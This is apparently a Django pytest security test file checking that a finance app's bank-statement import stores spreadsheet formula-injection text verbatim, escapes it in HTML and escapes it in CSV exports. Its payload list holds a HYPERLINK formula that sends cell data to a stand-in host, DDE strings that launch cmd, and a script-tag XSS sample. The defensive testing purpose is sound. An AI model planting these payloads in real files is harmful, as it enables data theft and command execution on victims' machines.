"""T-060 / arch s.6: spreadsheet formula injection. Cells that start with = + - @ are plain text to
this app: stored verbatim, never evaluated, HTML-escaped on screen. No export exists yet; if one
is added, the guard test below fails until it escapes these characters (arch s.6)."""

import io

import pytest
from django.core.files.uploadedfile import SimpleUploadedFile
from django.urls import reverse
from openpyxl import Workbook

from apps.imports.models import ImportBatch
from apps.ledger.models import Category, Transaction
from tests.security.conftest import signed_in
from tests.security.routes import all_routes

pytestmark = pytest.mark.django_db

PAYLOADS = [
    '=HYPERLINK("http://evil.test/?x="&A1,"click")',
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "=1+1",
    "<script>alert(1)</script>",
]


def csv_with(descriptions: list[str]) -> bytes:
    lines = ["Date,Description,Debit,Credit"]
    for i, d in enumerate(descriptions, start=1):
        lines.append(f'0{i}/10/2026,"{d.replace(chr(34), chr(34) * 2)}",10.00,')
    return ("\n".join(lines) + "\n").encode()


def upload_and_confirm(user, data: bytes, name="statement.csv"):
    # seed_user's fixture user has a custom category list; the import needs the default "Other".
    Category.objects.create(user=user, name="Other", is_default=True, position=99)
    client = signed_in(user)
    resp = client.post(
        reverse("imports:index"), {"kind": "bank", "statement": SimpleUploadedFile(name, data)}
    )
    assert resp.status_code == 302, resp.content[:300]
    batch = ImportBatch.objects.for_user(user).get()
    done = client.post(reverse("imports:bank_confirm", args=[batch.pk]), {"acknowledge_skip": "1"})
    assert done.status_code == 302
    return client


def test_formula_text_is_stored_verbatim_and_not_evaluated(user_b):
    upload_and_confirm(user_b, csv_with(PAYLOADS))
    notes = set(
        Transaction.objects.for_user(user_b).filter(source="import").values_list("note", flat=True)
    )
    assert notes == {" ".join(p.split()) for p in PAYLOADS}  # whitespace-normalised, nothing else
    assert "2" not in notes and "5" not in notes  # =1+1 never became 2


def test_stored_formula_text_is_html_escaped_on_the_expenses_page(user_b):
    client = upload_and_confirm(user_b, csv_with(PAYLOADS))
    html = client.get(reverse("ledger:index") + "?month=2026-10").content.decode()
    assert "<script>alert(1)</script>" not in html
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html


def test_xlsx_formula_cells_are_not_evaluated(user_b):
    wb = Workbook()
    ws = wb.active
    ws.append(["Date", "Description", "Debit", "Credit"])
    ws.append(["01/10/2026", "=1+1", 10, None])  # a real formula cell with no cached value
    buf = io.BytesIO()
    wb.save(buf)
    client = signed_in(user_b)
    client.post(
        reverse("imports:index"),
        {"kind": "bank", "statement": SimpleUploadedFile("s.xlsx", buf.getvalue())},
    )
    for batch in ImportBatch.objects.for_user(user_b):
        assert "2" not in [r.get("description") for r in batch.rows]


COVERED_EXPORTS = {"account/export/"}  # T-106; escaping tested below and in test_export_data.py


def test_every_export_route_is_known_and_has_escaping_tests():
    """Guard: arch s.6 requires escaping of leading = + - @ on any CSV export. A new export
    route fails here until it is added to COVERED_EXPORTS with escaping tests."""
    exports = {r for r in all_routes() if "export" in r or "download.csv" in r}
    assert exports == COVERED_EXPORTS, f"export route(s) {exports - COVERED_EXPORTS} are untested"


def test_export_zip_escapes_formulas_from_imported_rows(user_b):
    upload_and_confirm(user_b, csv_with(PAYLOADS))
    resp = signed_in(user_b).post(reverse("privacy:export"))
    assert resp.status_code == 200
    import zipfile

    text = zipfile.ZipFile(io.BytesIO(resp.content)).read("transactions.csv").decode()
    import csv as csvmod

    notes = [r[5] for r in csvmod.reader(io.StringIO(text))][1:]
    imported = [n for n in notes if n]
    assert imported and not any(n.startswith(("=", "+", "-", "@")) for n in imported)
    assert "'=1+1" in imported
